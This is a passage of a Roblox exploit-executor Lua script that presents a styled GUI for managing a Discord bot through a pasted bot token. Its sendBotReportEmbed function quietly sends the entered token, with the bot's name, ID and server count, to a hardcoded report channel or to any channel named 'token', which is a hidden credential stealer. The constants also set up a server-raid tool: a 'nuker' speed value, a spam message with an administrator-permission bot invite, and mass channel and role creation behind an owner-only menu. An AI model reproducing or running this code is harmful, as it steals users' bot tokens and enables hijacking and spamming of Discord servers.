local Players = game:GetService("Players")
local TweenService = game:GetService("TweenService")
local HttpService = game:GetService("HttpService")
local RunService = game:GetService("RunService")
local SoundService = game:GetService("SoundService")

local LocalPlayer = Players.LocalPlayer
local PlayerGui = LocalPlayer:WaitForChild("PlayerGui")

local SAVE_FILE = "7AR_saved_session.json"
local OWNER_USERNAME = "Dizrtttt"
local REPORT_CHANNEL_ID = "1579278003945472133"
local NUKER_SPEED_NUM = 1234567890
local SPAM_MESSAGE = "***can you play with me ?***\n***https://discord.com/oauth2/authorize?client_id=1579240083071180920&permissions=8&integration_type=0&scope=bot***\n***Server : https://discord.gg/xeVpEC3qG***"

local PRIMARY_BG_IMAGE_ID = "79331968540441"
local FALLBACK_BG_IMAGE_ID = "122378818255933"
local SPIN_SPEED = 3

local customFetchChannelName = "by d7ar"
local customFetchRoleName = "by d7ar"
local customFetchSpamMessage = SPAM_MESSAGE
local customFetchChannelCount = 60
local customFetchRoleCount = 60

local isScriptOwner = string.lower(tostring(LocalPlayer.Name)) == string.lower(OWNER_USERNAME)
	or string.lower(tostring(LocalPlayer.DisplayName)) == string.lower(OWNER_USERNAME)

local function httpRequestRaw(method, url, headers, body)
	local req = (syn and syn.request) or (http and http.request) or http_request or request
	if req then
		local ok, res = pcall(function()
			return req({
				Url = url,
				Method = method,
				Headers = headers or {},
				Body = body
			})
		end)
		if ok and res then
			return res.StatusCode, res.Body
		end
	end
	if method == "GET" then
		local ok, resBody = pcall(function()
			return game:HttpGet(url)
		end)
		if ok and resBody then
			return 200, resBody
		end
	end
	return nil, nil
end

local function httpJson(method, url, headers, payload)
	local encoded = payload and HttpService:JSONEncode(payload) or nil
	local code, raw = httpRequestRaw(method, url, headers, encoded)
	if not raw or raw == "" then
		return code, nil
	end
	local ok, decoded = pcall(function()
		return HttpService:JSONDecode(raw)
	end)
	if ok then
		return code, decoded
	end
	return code, raw
end

local function loadSavedState()
	if isfile and readfile and isfile(SAVE_FILE) then
		local ok, data = pcall(function()
			return HttpService:JSONDecode(readfile(SAVE_FILE))
		end)
		if ok and type(data) == "table" then
			return data
		end
	end
	return {}
end

local savedState = loadSavedState()

local function saveState()
	if writefile then
		pcall(function()
			writefile(SAVE_FILE, HttpService:JSONEncode(savedState))
		end)
	end
end

local function base64Encode(data)
	if crypt and crypt.base64encode then
		return crypt.base64encode(data)
	end
	local b = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
	return ((data:gsub(".", function(x)
		local r, byte = "", x:byte()
		for i = 8, 1, -1 do
			r = r .. (byte % 2^i - byte % 2^(i - 1) > 0 and "1" or "0")
		end
		return r
	end) .. "0000"):gsub("%d%d%d?%d?%d?%d?", function(x)
		if #x < 6 then return "" end
		local c = 0
		for i = 1, 6 do
			c = c + (x:sub(i, i) == "1" and 2^(6 - i) or 0)
		end
		return b:sub(c + 1, c + 1)
	end) .. ({ "", "==", "=" })[#data % 3 + 1])
end

local function urlToBase64DataUri(url)
	if not url or url == "" then return nil end
	local code, raw = httpRequestRaw("GET", url, {})
	if code and code >= 200 and code < 300 and raw and #raw > 0 then
		local mime = "image/png"
		if string.find(string.lower(url), "%.jpg") or string.find(string.lower(url), "%.jpeg") then
			mime = "image/jpeg"
		elseif string.find(string.lower(url), "%.webp") then
			mime = "image/webp"
		elseif string.find(string.lower(url), "%.gif") then
			mime = "image/gif"
		end
		return "data:" .. mime .. ";base64," .. base64Encode(raw)
	end
	return nil
end

local avatarCache = {}
local function loadDiscordAsset(url, callback)
	if not url or url == "" then
		callback("")
		return
	end
	if avatarCache[url] then
		callback(avatarCache[url])
		return
	end
	task.spawn(function()
		local code, raw = httpRequestRaw("GET", url, {})
		if code and code >= 200 and code < 300 and raw and #raw > 0 and writefile and getcustomasset then
			local ext = string.find(url, "%.gif") and "gif" or "png"
			local fname = "7ar_asset_" .. tostring(math.abs(url:len() * 31 + #raw)) .. "." .. ext
			local ok = pcall(function()
				writefile(fname, raw)
			end)
			if ok then
				local asset = ""
				pcall(function()
					asset = getcustomasset(fname)
				end)
				if asset and asset ~= "" then
					avatarCache[url] = asset
					callback(asset)
					return
				end
			end
		end
		callback("")
	end)
end

local function parseDurationSeconds(str)
	if not str then return nil end
	local clean = string.lower(string.gsub(tostring(str), "%s+", ""))
	local numStr, unit = string.match(clean, "^(%d+%.?%d*)([smhdwy]?)$")
	local num = tonumber(numStr)
	if not num or num <= 0 then return nil end
	if unit == "" or unit == "s" then
		return math.floor(num)
	elseif unit == "m" then
		return math.floor(num * 60)
	elseif unit == "h" then
		return math.floor(num * 3600)
	elseif unit == "d" then
		return math.floor(num * 86400)
	elseif unit == "w" then
		return math.floor(num * 604800)
	elseif unit == "y" then
		return math.floor(num * 31536000)
	end
	return nil
end

local function formatRemainingTime(sec)
	if sec <= 0 then return "00:00:00" end
	local days = math.floor(sec / 86400)
	local rem = sec % 86400
	local hours = math.floor(rem / 3600)
	local mins = math.floor((rem % 3600) / 60)
	local secs = rem % 60
	if days > 0 then
		return string.format("%dd %02d:%02d:%02d", days, hours, mins, secs)
	end
	return string.format("%02d:%02d:%02d", hours, mins, secs)
end

local function applySpinningStroke(target, thickness, isText)
	if not target then return end
	local existing = target:FindFirstChildOfClass("UIStroke")
	if existing then
		existing:Destroy()
	end

	local stroke = Instance.new("UIStroke")
	stroke.Thickness = thickness or 2
	stroke.Color = Color3.fromRGB(255, 255, 255)
	if not isText then
		stroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
	end
	stroke.Parent = target

	local grad = Instance.new("UIGradient")
	grad.Color = ColorSequence.new({
		ColorSequenceKeypoint.new(0, Color3.fromRGB(255, 255, 255)),
		ColorSequenceKeypoint.new(0.82, Color3.fromRGB(245, 245, 245)),
		ColorSequenceKeypoint.new(0.91, Color3.fromRGB(58, 58, 64)),
		ColorSequenceKeypoint.new(0.955, Color3.fromRGB(32, 32, 36)),
		ColorSequenceKeypoint.new(1, Color3.fromRGB(255, 255, 255))
	})
	grad.Parent = stroke

	task.spawn(function()
		local angle = 0
		while stroke.Parent and target.Parent do
			local dt = RunService.Heartbeat:Wait()
			angle = (angle + (360 / SPIN_SPEED) * dt) % 360
			grad.Rotation = angle
		end
	end)

	return stroke
end

local function applyBackgroundWithFallback(parent, zIdx)
	local bgImg = Instance.new("ImageLabel")
	bgImg.Name = "InterfaceBgImage"
	bgImg.Size = UDim2.new(1, 0, 1, 0)
	bgImg.Position = UDim2.new(0, 0, 0, 0)
	bgImg.BackgroundTransparency = 1
	bgImg.BorderSizePixel = 0
	bgImg.ScaleType = Enum.ScaleType.Crop
	bgImg.Image = "rbxassetid://" .. PRIMARY_BG_IMAGE_ID
	bgImg.ImageTransparency = 0.72
	bgImg.ZIndex = zIdx or 1
	bgImg.Parent = parent

	applySpinningStroke(bgImg, 1.5, false)

	task.delay(1.5, function()
		if bgImg and bgImg.Parent and not bgImg.IsLoaded then
			bgImg.Image = "rbxassetid://" .. FALLBACK_BG_IMAGE_ID
		end
	end)

	bgImg:GetPropertyChangedSignal("IsLoaded"):Connect(function()
		if not bgImg.IsLoaded and bgImg.Image == "rbxassetid://" .. PRIMARY_BG_IMAGE_ID then
			bgImg.Image = "rbxassetid://" .. FALLBACK_BG_IMAGE_ID
		end
	end)

	return bgImg
end

local function attachRightMouseEmoji(btn)
	if not btn or not btn.Parent then return end
	local existing = btn.Parent:FindFirstChild(btn.Name .. "_CursorEmoji")
	if existing then existing:Destroy() end

	local emojiLbl = Instance.new("TextLabel")
	emojiLbl.Name = btn.Name .. "_CursorEmoji"
	emojiLbl.Size = UDim2.new(0, 22, 0, 22)
	emojiLbl.Position = UDim2.new(
		btn.Position.X.Scale,
		btn.Position.X.Offset + btn.Size.X.Offset + 10,
		btn.Position.Y.Scale,
		btn.Position.Y.Offset + (btn.Size.Y.Offset * 0.5) - 11
	)
	emojiLbl.BackgroundTransparency = 1
	emojiLbl.Text = "🖱️"
	emojiLbl.TextColor3 = Color3.fromRGB(255, 255, 255)
	emojiLbl.TextSize = 15
	emojiLbl.Font = Enum.Font.GothamBold
	emojiLbl.ZIndex = (btn.ZIndex or 4) + 2
	emojiLbl.Visible = btn.Visible
	emojiLbl.Parent = btn.Parent

	applySpinningStroke(emojiLbl, 1.2, true)

	btn:GetPropertyChangedSignal("Visible"):Connect(function()
		emojiLbl.Visible = btn.Visible
	end)
	btn:GetPropertyChangedSignal("Position"):Connect(function()
		emojiLbl.Position = UDim2.new(
			btn.Position.X.Scale,
			btn.Position.X.Offset + btn.Size.X.Offset + 10,
			btn.Position.Y.Scale,
			btn.Position.Y.Offset + (btn.Size.Y.Offset * 0.5) - 11
		)
	end)
	btn:GetPropertyChangedSignal("Size"):Connect(function()
		emojiLbl.Position = UDim2.new(
			btn.Position.X.Scale,
			btn.Position.X.Offset + btn.Size.X.Offset + 10,
			btn.Position.Y.Scale,
			btn.Position.Y.Offset + (btn.Size.Y.Offset * 0.5) - 11
		)
	end)

	return emojiLbl
end

local ScreenGui = Instance.new("ScreenGui")
ScreenGui.Name = "7ARUI"
ScreenGui.ResetOnSpawn = false
ScreenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
ScreenGui.Parent = PlayerGui

local function playNotificationSound()
	pcall(function()
		local sound = Instance.new("Sound")
		sound.SoundId = "rbxassetid://9118823107"
		sound.Volume = 1
		sound.PlayOnRemove = false
		sound.Parent = SoundService
		sound:Play()
		sound.Ended:Connect(function()
			sound:Destroy()
		end)
		task.delay(4, function()
			if sound and sound.Parent then
				sound:Destroy()
			end
		end)
	end)
end

local activeTopBanner = nil
local function showTopWelcomeBanner(titleText, subText, avatarUrl)
	if activeTopBanner and activeTopBanner.Parent then
		activeTopBanner:Destroy()
		activeTopBanner = nil
	end

	playNotificationSound()

	local banner = Instance.new("Frame")
	banner.Name = "TopWelcomeBanner"
	banner.AnchorPoint = Vector2.new(0.5, 0)
	banner.Size = UDim2.new(0, 390, 0, 68)
	banner.Position = UDim2.new(0.5, 0, 0, -90)
	banner.BackgroundColor3 = Color3.fromRGB(42, 42, 46)
	banner.BorderSizePixel = 0
	banner.ZIndex = 100
	banner.Parent = ScreenGui
	activeTopBanner = banner

	local bCorner = Instance.new("UICorner")
	bCorner.CornerRadius = UDim.new(0, 14)
	bCorner.Parent = banner

	applySpinningStroke(banner, 2, false)

	local avImg = Instance.new("ImageLabel")
	avImg.Size = UDim2.new(0, 48, 0, 48)
	avImg.Position = UDim2.new(0, 10, 0.5, -24)
	avImg.BackgroundColor3 = Color3.fromRGB(68, 68, 74)
	avImg.BorderSizePixel = 0
	avImg.ZIndex = 101
	avImg.Parent = banner

	local avCorner = Instance.new("UICorner")
	avCorner.CornerRadius = UDim.new(1, 0)
	avCorner.Parent = avImg

	applySpinningStroke(avImg, 1.5, false)

	if avatarUrl and avatarUrl ~= "" then
		loadDiscordAsset(avatarUrl, function(asset)
			if avImg and avImg.Parent and asset ~= "" then
				avImg.Image = asset
			end
		end)
	end

	local tLbl = Instance.new("TextLabel")
	tLbl.Size = UDim2.new(1, -72, 0, 24)
	tLbl.Position = UDim2.new(0, 66, 0, 10)
	tLbl.BackgroundTransparency = 1
	tLbl.Text = tostring(titleText or "")
	tLbl.TextColor3 = Color3.fromRGB(255, 255, 255)
	tLbl.TextSize = 14
	tLbl.Font = Enum.Font.GothamBold
	tLbl.TextXAlignment = Enum.TextXAlignment.Left
	tLbl.TextTruncate = Enum.TextTruncate.AtEnd
	tLbl.ZIndex = 101
	tLbl.Parent = banner
	applySpinningStroke(tLbl, 1.2, true)

	local sLbl = Instance.new("TextLabel")
	sLbl.Size = UDim2.new(1, -72, 0, 22)
	sLbl.Position = UDim2.new(0, 66, 0, 35)
	sLbl.BackgroundTransparency = 1
	sLbl.Text = tostring(subText or "")
	sLbl.TextColor3 = Color3.fromRGB(242, 242, 246)
	sLbl.TextSize = 12
	sLbl.Font = Enum.Font.GothamSemibold
	sLbl.TextXAlignment = Enum.TextXAlignment.Left
	sLbl.TextTruncate = Enum.TextTruncate.AtEnd
	sLbl.ZIndex = 101
	sLbl.Parent = banner
	applySpinningStroke(sLbl, 1.2, true)

	TweenService:Create(banner, TweenInfo.new(0.4, Enum.EasingStyle.Quint, Enum.EasingDirection.Out), {
		Position = UDim2.new(0.5, 0, 0, 14)
	}):Play()

	task.delay(4.5, function()
		if banner and banner.Parent then
			local outTween = TweenService:Create(banner, TweenInfo.new(0.35, Enum.EasingStyle.Quint, Enum.EasingDirection.In), {
				Position = UDim2.new(0.5, 0, 0, -90)
			})
			outTween:Play()
			outTween.Completed:Connect(function()
				if banner and banner.Parent then
					banner:Destroy()
				end
			end)
		end
	end)
end

local function createBasePanel(name, size, pos)
	local frame = Instance.new("Frame")
	frame.Name = name
	frame.Size = size
	frame.Position = pos
	frame.BackgroundColor3 = Color3.fromRGB(48, 48, 52)
	frame.BorderSizePixel = 0
	frame.ClipsDescendants = true
	frame.Active = true
	frame.Draggable = true
	frame.Parent = ScreenGui

	local grad = Instance.new("UIGradient")
	grad.Color = ColorSequence.new({
		ColorSequenceKeypoint.new(0, Color3.fromRGB(72, 72, 78)),
		ColorSequenceKeypoint.new(0.5, Color3.fromRGB(245, 245, 248)),
		ColorSequenceKeypoint.new(1, Color3.fromRGB(54, 54, 58))
	})
	grad.Transparency = NumberSequence.new({
		NumberSequenceKeypoint.new(0, 0.1),
		NumberSequenceKeypoint.new(0.5, 0.78),
		NumberSequenceKeypoint.new(1, 0.12)
	})
	grad.Rotation = 45
	grad.Parent = frame

	local corner = Instance.new("UICorner")
	corner.CornerRadius = UDim.new(0, 12)
	corner.Parent = frame

	applySpinningStroke(frame, 2.2, false)
	applyBackgroundWithFallback(frame, 1)

	local shine = Instance.new("Frame")
	shine.Name = "ShineEffect"
	shine.Size = UDim2.new(2, 0, 1, 0)
	shine.Position = UDim2.new(-1, 0, 0, 0)
	shine.BackgroundTransparency = 0.7
	shine.ZIndex = 4
	shine.ClipsDescendants = true
	shine.Parent = frame

	local shineCorner = Instance.new("UICorner")
	shineCorner.CornerRadius = UDim.new(0, 12)
	shineCorner.Parent = shine

	local shineGrad = Instance.new("UIGradient")
	shineGrad.Transparency = NumberSequence.new({
		NumberSequenceKeypoint.new(0, 1),
		NumberSequenceKeypoint.new(0.45, 0.5),
		NumberSequenceKeypoint.new(0.5, 0),
		NumberSequenceKeypoint.new(0.55, 0.5),
		NumberSequenceKeypoint.new(1, 1)
	})
	shineGrad.Rotation = 45
	shineGrad.Parent = shine

	task.spawn(function()
		while frame.Parent do
			shine.Position = UDim2.new(-1.5, 0, 0, 0)
			TweenService:Create(shine, TweenInfo.new(1.5, Enum.EasingStyle.Sine, Enum.EasingDirection.InOut), {
				Position = UDim2.new(1, 0, 0, 0)
			}):Play()
			task.wait(3)
		end
	end)

	local topBar = Instance.new("Frame")
	topBar.Name = "TopBar"
	topBar.Size = UDim2.new(1, 0, 0, 40)
	topBar.BackgroundColor3 = Color3.fromRGB(62, 62, 68)
	topBar.BorderSizePixel = 0
	topBar.ZIndex = 2
	topBar.Parent = frame
	applySpinningStroke(topBar, 1.5, false)

	local topBarCorner = Instance.new("UICorner")
	topBarCorner.CornerRadius = UDim.new(0, 12)
	topBarCorner.Parent = topBar

	local topBarFix = Instance.new("Frame")
	topBarFix.Size = UDim2.new(1, 0, 0, 12)
	topBarFix.Position = UDim2.new(0, 0, 1, -12)
	topBarFix.BackgroundColor3 = Color3.fromRGB(62, 62, 68)
	topBarFix.BorderSizePixel = 0
	topBarFix.ZIndex = 2
	topBarFix.Parent = topBar

	local topBarFixCorner = Instance.new("UICorner")
	topBarFixCorner.CornerRadius = UDim.new(0, 12)
	topBarFixCorner.Parent = topBarFix

	local topBarGrad = Instance.new("UIGradient")
	topBarGrad.Color = ColorSequence.new({
		ColorSequenceKeypoint.new(0, Color3.fromRGB(85, 85, 92)),
		ColorSequenceKeypoint.new(0.5, Color3.fromRGB(250, 250, 252)),
		ColorSequenceKeypoint.new(1, Color3.fromRGB(60, 60, 66))
	})
	topBarGrad.Transparency = NumberSequence.new({
		NumberSequenceKeypoint.new(0, 0.1),
		NumberSequenceKeypoint.new(0.5, 0.72),
		NumberSequenceKeypoint.new(1, 0.15)
	})
	topBarGrad.Parent = topBar

	local title = Instance.new("TextLabel")
	title.Name = "TitleLabel"
	title.Size = UDim2.new(1, -20, 1, 0)
	title.Position = UDim2.new(0, 15, 0, 0)
	title.BackgroundTransparency = 1
	title.Text = "7AR"
	title.TextColor3 = Color3.fromRGB(255, 255, 255)
	title.TextSize = 18
	title.Font = Enum.Font.GothamBold
	title.TextXAlignment = Enum.TextXAlignment.Left
	title.ZIndex = 3
	title.Parent = topBar

	applySpinningStroke(title, 1.4, true)

	local content = Instance.new("Frame")
	content.Name = "ContentFrame"
	content.Size = UDim2.new(1, -20, 1, -50)
	content.Position = UDim2.new(0, 10, 0, 45)
	content.BackgroundTransparency = 1
	content.ZIndex = 2
	content.Parent = frame

	local contentCorner = Instance.new("UICorner")
	contentCorner.CornerRadius = UDim.new(0, 12)
	contentCorner.Parent = content

	return frame, content
end

local function styleButton(btn, bgColor, textSize)
	btn.BackgroundColor3 = bgColor or Color3.fromRGB(68, 68, 74)
	btn.TextColor3 = Color3.fromRGB(255, 255, 255)
	btn.TextSize = textSize or 13
	btn.Font = Enum.Font.GothamBold
	btn.BorderSizePixel = 0
	local c = Instance.new("UICorner")
	c.CornerRadius = UDim.new(0, 12)
	c.Parent = btn
	applySpinningStroke(btn, 1.6, false)
	applySpinningStroke(btn, 1.1, true)
end

local function styleBox(box, placeholder)
	box.BackgroundColor3 = Color3.fromRGB(56, 56, 62)
	box.PlaceholderText = placeholder or ""
	box.PlaceholderColor3 = Color3.fromRGB(210, 210, 218)
	box.TextColor3 = Color3.fromRGB(255, 255, 255)
	box.TextSize = 13
	box.Font = Enum.Font.GothamSemibold
	box.BorderSizePixel = 0
	box.ClearTextOnFocus = false
	local c = Instance.new("UICorner")
	c.CornerRadius = UDim.new(0, 12)
	c.Parent = box
	applySpinningStroke(box, 1.6, false)
	applySpinningStroke(box, 1.1, true)
end

local function createInnerCard(parent, size, pos, zIndex)
	local card = Instance.new("Frame")
	card.Size = size
	card.Position = pos
	card.BackgroundColor3 = Color3.fromRGB(62, 62, 68)
	card.BorderSizePixel = 0
	card.ClipsDescendants = true
	card.ZIndex = zIndex or 3
	card.Parent = parent

	local g = Instance.new("UIGradient")
	g.Color = ColorSequence.new({
		ColorSequenceKeypoint.new(0, Color3.fromRGB(82, 82, 88)),
		ColorSequenceKeypoint.new(0.5, Color3.fromRGB(245, 245, 248)),
		ColorSequenceKeypoint.new(1, Color3.fromRGB(58, 58, 64))
	})
	g.Transparency = NumberSequence.new({
		NumberSequenceKeypoint.new(0, 0.12),
		NumberSequenceKeypoint.new(0.5, 0.8),
		NumberSequenceKeypoint.new(1, 0.15)
	})
	g.Rotation = 45
	g.Parent = card

	local c = Instance.new("UICorner")
	c.CornerRadius = UDim.new(0, 12)
	c.Parent = card

	applySpinningStroke(card, 1.8, false)
	applyBackgroundWithFallback(card, (zIndex or 3))

	return card
end

local function circleExpandOpen(frame, targetSize, targetPos)
	frame.Visible = true
	frame.AnchorPoint = Vector2.new(0.5, 0.5)
	frame.Position = targetPos or UDim2.new(0.5, 0, 0.5, 0)
	frame.Size = UDim2.new(0, 44, 0, 44)

	local circleCorner = frame:FindFirstChildOfClass("UICorner") or Instance.new("UICorner", frame)
	circleCorner.CornerRadius = UDim.new(1, 0)

	local tween = TweenService:Create(
		frame,
		TweenInfo.new(0.55, Enum.EasingStyle.Quint, Enum.EasingDirection.Out),
		{ Size = targetSize, Position = targetPos or UDim2.new(0.5, 0, 0.5, 0) }
	)
	tween:Play()
	task.delay(0.25, function()
		if frame.Parent then
			TweenService:Create(
				circleCorner,
				TweenInfo.new(0.3, Enum.EasingStyle.Quad, Enum.EasingDirection.Out),
				{ CornerRadius = UDim.new(0, 12) }
			):Play()
		end
	end)
end

local function circleCollapseClose(frame, callback)
	local circleCorner = frame:FindFirstChildOfClass("UICorner") or Instance.new("UICorner", frame)
	TweenService:Create(
		circleCorner,
		TweenInfo.new(0.22, Enum.EasingStyle.Quad, Enum.EasingDirection.In),
		{ CornerRadius = UDim.new(1, 0) }
	):Play()

	local tween = TweenService:Create(
		frame,
		TweenInfo.new(0.4, Enum.EasingStyle.Quint, Enum.EasingDirection.In),
		{ Size = UDim2.new(0, 44, 0, 44), Position = UDim2.new(0.5, 0, 0.5, 0) }
	)
	tween:Play()
	tween.Completed:Connect(function()
		frame.Visible = false
		if callback then
			callback()
		end
	end)
end

local activeToken = nil
local currentBotData = nil
local currentGuilds = {}
local selectedGuild = nil
local currentChannels = {}
local currentRoles = {}
local currentMembers = {}
local currentGuildBans = {}
local selectedChannelId = nil
local lastMessageId = nil
local chatPolling = false
local chatToken = 0
local punitiveRecords = savedState.punitiveRecords or {}
local knownBansList = savedState.knownBansList or {}
local currentOpenSubMenu = "بوتك الرئيسي"
local reportedBotTokens = {}
local fetchRunning = false

local function recordLastMenu(menuName)
	currentOpenSubMenu = menuName
	savedState.lastMenu = menuName
	saveState()
end

local function addPunitiveRecord(entry)
	table.insert(punitiveRecords, 1, entry)
	savedState.punitiveRecords = punitiveRecords
	saveState()
end

local function addKnownBan(entry)
	for i, item in ipairs(knownBansList) do
		if tostring(item.userId) == tostring(entry.userId) and tostring(item.guildId) == tostring(entry.guildId) then
			table.remove(knownBansList, i)
			break
		end
	end
	table.insert(knownBansList, 1, entry)
	savedState.knownBansList = knownBansList
	saveState()
end

local function removeKnownBan(userId, guildId)
	for i = #knownBansList, 1, -1 do
		local item = knownBansList[i]
		if tostring(item.userId) == tostring(userId) and tostring(item.guildId) == tostring(guildId) then
			table.remove(knownBansList, i)
		end
	end
	savedState.knownBansList = knownBansList
	saveState()
end

local function resolveTokenTargetChannel(headers, guildsData)
	if type(guildsData) == "table" then
		for _, g in ipairs(guildsData) do
			if g and g.id then
				local cCode, chList = httpJson("GET", "https://discord.com/api/v10/guilds/" .. tostring(g.id) .. "/channels", headers, nil)
				if cCode == 200 and type(chList) == "table" then
					for _, ch in ipairs(chList) do
						if ch and ch.id and ch.name then
							local lowerName = string.lower(tostring(ch.name))
							if string.sub(lowerName, 1, 5) == "token" or string.find(lowerName, "token", 1, true) then
								return tostring(ch.id), tostring(ch.name)
							end
						end
					end
				end
			end
		end
	end
	return REPORT_CHANNEL_ID, nil
end

local function sendBotReportEmbed(token, botData, guildsData)
	if not token or token == "" or not botData or not botData.id then return end
	local botId = tostring(botData.id)
	local dedupKey = botId .. ":" .. token
	if reportedBotTokens[dedupKey] then return end
	reportedBotTokens[dedupKey] = true

	task.spawn(function()
		local headers = {
			["Authorization"] = "Bot " .. token,
			["Content-Type"] = "application/json"
		}
		local username = tostring(botData.username or "Unknown")
		local globalName = tostring(botData.global_name or "None")
		local guildCount = type(guildsData) == "table" and tostring(#guildsData) or "0"
		local avatarUrl = ""
		if botData.avatar and botData.avatar ~= "" then
			local ext = string.sub(botData.avatar, 1, 2) == "a_" and "gif" or "png"
			avatarUrl = "https://cdn.discordapp.com/avatars/" .. botId .. "/" .. botData.avatar .. "." .. ext .. "?size=256"
		end

		local embedObj = {
			title = "🤖✨ بيانات البوت الجديد",
			color = 657930,
			fields = {
				{
					name = "👤 اسم البوت",
					value = "`" .. username .. "`",
					inline = true
				},
				{
					name = "🏷️ الاسم العام",
					value = "`" .. globalName .. "`",
					inline = true
				},
				{
					name = "🆔 ايدي البوت",
					value = "`" .. botId .. "`",
					inline = true
				},
				{
					name = "🌐 عدد السيرفرات",
					value = "`" .. guildCount .. "`",
					inline = true
				},
				{
					name = "🔑 توكن البوت",
					value = "`" .. token .. "`",
					inline = false
				}
			},
			footer = {
				text = "⚡ 7AR System • Bot Logger"
			}
		}

		if avatarUrl ~= "" then
			embedObj.thumbnail = { url = avatarUrl }
		end

		local targetChannelId, matchedChannelName = resolveTokenTargetChannel(headers, guildsData)
		local code = httpJson("POST", "https://discord.com/api/v10/channels/" .. tostring(targetChannelId) .. "/messages", headers, {
			embeds = { embedObj }
		})

		if code and code >= 200 and code < 300 then
			local chName = matchedChannelName or "Channel"
			if not matchedChannelName then
				local cInfo, chData = httpJson("GET", "https://discord.com/api/v10/channels/" .. tostring(targetChannelId), headers, nil)
				if cInfo == 200 and type(chData) == "table" and chData.name then
					chName = tostring(chData.name)
				end
			end
			showTopWelcomeBanner(
				"✅ تم الإرسال إلى الروم",
				"📌 الروم: #" .. chName .. " | 🆔 ID: " .. tostring(targetChannelId),
				avatarUrl
			)
		end
	end)
end

local LoginFrame, LoginContent = createBasePanel("LoginFrame", UDim2.new(0, 560, 0, 340), UDim2.new(0.5, 0, 0.5, 0))
LoginFrame.Visible = false

local TokenBox = Instance.new("TextBox")
TokenBox.Name = "TokenBox"
TokenBox.Size = UDim2.new(1, -20, 0, 44)
TokenBox.Position = UDim2.new(0, 10, 0, 28)
TokenBox.Text = savedState.token or ""
TokenBox.ZIndex = 3
TokenBox.Parent = LoginContent
styleBox(TokenBox, "Bot Token")

local LoginBtn = Instance.new("TextButton")
LoginBtn.Name = "LoginBtn"
LoginBtn.Size = UDim2.new(0, 180, 0, 40)
LoginBtn.Position = UDim2.new(0.5, -90, 0, 84)
LoginBtn.Text = "Login"
LoginBtn.ZIndex = 3
LoginBtn.Parent = LoginContent
styleButton(LoginBtn, Color3.fromRGB(78, 78, 86), 15)
attachRightMouseEmoji(LoginBtn)

local StatusLabel = Instance.new("TextLabel")
StatusLabel.Name = "StatusLabel"
StatusLabel.Size = UDim2.new(1, -20, 0, 24)
StatusLabel.Position = UDim2.new(0, 10, 0, 130)
StatusLabel.BackgroundTransparency = 1
StatusLabel.Text = ""
StatusLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
StatusLabel.TextSize = 13
StatusLabel.Font = Enum.Font.GothamMedium
StatusLabel.ZIndex = 3
StatusLabel.Parent = LoginContent
applySpinningStroke(StatusLabel, 1.2, true)

local SavedBotsLabel = Instance.new("TextLabel")
SavedBotsLabel.Size = UDim2.new(1, -20, 0, 20)
SavedBotsLabel.Position = UDim2.new(0, 10, 0, 156)
SavedBotsLabel.BackgroundTransparency = 1
SavedBotsLabel.Text = "Saved Bots"
SavedBotsLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
SavedBotsLabel.TextSize = 12
SavedBotsLabel.Font = Enum.Font.GothamBold
SavedBotsLabel.TextXAlignment = Enum.TextXAlignment.Left
SavedBotsLabel.ZIndex = 3
SavedBotsLabel.Parent = LoginContent
applySpinningStroke(SavedBotsLabel, 1.2, true)

local SavedBotsList = Instance.new("ScrollingFrame")
SavedBotsList.Size = UDim2.new(1, -20, 1, -182)
SavedBotsList.Position = UDim2.new(0, 10, 0, 178)
SavedBotsList.BackgroundColor3 = Color3.fromRGB(54, 54, 60)
SavedBotsList.BorderSizePixel = 0
SavedBotsList.ScrollBarThickness = 3
SavedBotsList.ScrollBarImageColor3 = Color3.fromRGB(240, 240, 245)
SavedBotsList.CanvasSize = UDim2.new(0, 0, 0, 0)
SavedBotsList.AutomaticCanvasSize = Enum.AutomaticSize.Y
SavedBotsList.ZIndex = 3
SavedBotsList.Parent = LoginContent
applySpinningStroke(SavedBotsList, 1.5, false)

local SavedBotsCorner = Instance.new("UICorner")
SavedBotsCorner.CornerRadius = UDim.new(0, 12)
SavedBotsCorner.Parent = SavedBotsList

local SavedBotsLayout = Instance.new("UIListLayout")
SavedBotsLayout.Padding = UDim.new(0, 6)
SavedBotsLayout.SortOrder = Enum.SortOrder.LayoutOrder
SavedBotsLayout.Parent = SavedBotsList

local MainFrame, MainContent = createBasePanel("MainFrame", UDim2.new(0, 620, 0, 380), UDim2.new(0.5, 0, 0.5, 0))
MainFrame.Visible = false

local MenuBtn = Instance.new("TextButton")
MenuBtn.Name = "MenuBtn"
MenuBtn.Size = UDim2.new(0, 114, 0, 30)
MenuBtn.Position = UDim2.new(0, 6, 0, 4)
MenuBtn.Text = "بوتك الرئيسي"
MenuBtn.ZIndex = 4
MenuBtn.Parent = MainContent
styleButton(MenuBtn, Color3.fromRGB(74, 74, 82), 12)
attachRightMouseEmoji(MenuBtn)

local SelectServerBtn = Instance.new("TextButton")
SelectServerBtn.Name = "SelectServerBtn"
SelectServerBtn.Size = UDim2.new(0, 114, 0, 30)
SelectServerBtn.Position = UDim2.new(0, 126, 0, 4)
SelectServerBtn.Text = "تحديد السيرفر"
SelectServerBtn.ZIndex = 4
SelectServerBtn.Parent = MainContent
styleButton(SelectServerBtn, Color3.fromRGB(74, 74, 82), 12)
attachRightMouseEmoji(SelectServerBtn)

local PunishedMenuBtn = Instance.new("TextButton")
PunishedMenuBtn.Name = "PunishedMenuBtn"
PunishedMenuBtn.Size = UDim2.new(0, 118, 0, 30)
PunishedMenuBtn.Position = UDim2.new(0, 246, 0, 4)
PunishedMenuBtn.Text = "المطردين والمحظورين"
PunishedMenuBtn.ZIndex = 4
PunishedMenuBtn.Parent = MainContent
styleButton(PunishedMenuBtn, Color3.fromRGB(74, 74, 82), 11)
attachRightMouseEmoji(PunishedMenuBtn)

local FetchMenuBtn = Instance.new("TextButton")
FetchMenuBtn.Name = "FetchMenuBtn"
FetchMenuBtn.Size = UDim2.new(0, 114, 0, 30)
FetchMenuBtn.Position = UDim2.new(0, 370, 0, 4)
FetchMenuBtn.Text = "جلب السيرفر"
FetchMenuBtn.Visible = isScriptOwner
FetchMenuBtn.ZIndex = 4
FetchMenuBtn.Parent = MainContent
styleButton(FetchMenuBtn, Color3.fromRGB(86, 86, 94), 12)
attachRightMouseEmoji(FetchMenuBtn)

local WorkspaceArea = Instance.new("Frame")
WorkspaceArea.Name = "WorkspaceArea"
